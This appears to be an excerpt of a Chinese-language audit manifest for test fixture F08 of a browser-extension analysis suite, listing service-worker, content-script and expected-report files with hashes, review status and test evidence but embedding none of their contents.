- SHA-256：`2f1250bf9cb4f8f0b52a299cd3dda7ec32bcfd0aa36d0e25564c82427faaffe7`
- 用途：fixture F08 V1 service worker（与 F01 同模板，仅 BEHAVIOR 不同）
- 对应需求：T003
- 相关测试/证据：test:fixtures live 8/8
- 阅读状态：full-template；结论：finding；关联：F-14 (证据：同 F01)

> 未全文嵌入：04_fixtures/F08/v1/sw.js（108 行，4304 字节）。全文见工作目录同路径文件，以上 SHA-256 为准。
> Fixture 模板说明：F02–F08 的 sw.js/content.js 与 F01 同模板，已用 diff 验证（仅头部注释与 BEHAVIOR 常量不同）；F01 全文见本包 PACK 06。

## 04_fixtures/F08/v1/content.js

- SHA-256：`0da15d772e0f6e04f5871e421f302ac6ffce3bc46ef2991d5fd9596ca3a9534e`
- 用途：fixture F08 V1 content script（与 F01 同模板）
- 对应需求：T003
- 相关测试/证据：test:fixtures live 8/8
- 阅读状态：full-template；结论：clean

> 未全文嵌入：04_fixtures/F08/v1/content.js（12 行，425 字节）。全文见工作目录同路径文件，以上 SHA-256 为准。
> Fixture 模板说明：F02–F08 的 sw.js/content.js 与 F01 同模板，已用 diff 验证（仅头部注释与 BEHAVIOR 常量不同）；F01 全文见本包 PACK 06。

## 04_fixtures/F08/v2/sw.js

- SHA-256：`b304a6eeeeb3e02b4a90cdb966afd9b65829d8a51938cafc412f6b93e3cb3815`
- 用途：fixture F08 V2 service worker（与 F01 同模板，仅 BEHAVIOR 不同）
- 对应需求：T003
- 相关测试/证据：test:fixtures live 8/8
- 阅读状态：full-template；结论：finding；关联：F-14 (证据：同 F01)

> 未全文嵌入：04_fixtures/F08/v2/sw.js（108 行，4304 字节）。全文见工作目录同路径文件，以上 SHA-256 为准。
> Fixture 模板说明：F02–F08 的 sw.js/content.js 与 F01 同模板，已用 diff 验证（仅头部注释与 BEHAVIOR 常量不同）；F01 全文见本包 PACK 06。

## 04_fixtures/F08/v2/content.js

- SHA-256：`0da15d772e0f6e04f5871e421f302ac6ffce3bc46ef2991d5fd9596ca3a9534e`
- 用途：fixture F08 V2 content script（与 F01 同模板）
- 对应需求：T003
- 相关测试/证据：test:fixtures live 8/8
- 阅读状态：full-template；结论：clean

> 未全文嵌入：04_fixtures/F08/v2/content.js（12 行，425 字节）。全文见工作目录同路径文件，以上 SHA-256 为准。
> Fixture 模板说明：F02–F08 的 sw.js/content.js 与 F01 同模板，已用 diff 验证（仅头部注释与 BEHAVIOR 常量不同）；F01 全文见本包 PACK 06。

## 04_fixtures/F08/expected.json

- SHA-256：`f7a29a26b91b66d0233dd58ba7a6d36b7773c826514c207f16a9651cd9e5198e`
- 用途：fixture F08 冻结预期报告
- 对应需求：T009
- 相关测试/证据：test:golden 35/35, test:oracle 32/32
- 阅读状态：not-read；结论：not-read；关联：未逐个全文阅读：以 test:golden/test:oracle 运行证据为准；F01 已全文阅读

> 未全文嵌入：04_fixtures/F08/expected.json（72 行，3097 字节）。全文见工作目录同路径文件，以上 SHA-256 为准。
> 预期报告说明：内容由 test:golden 35/35 与 test:oracle 32/32 验证；F01 全文见本包 PACK 06。
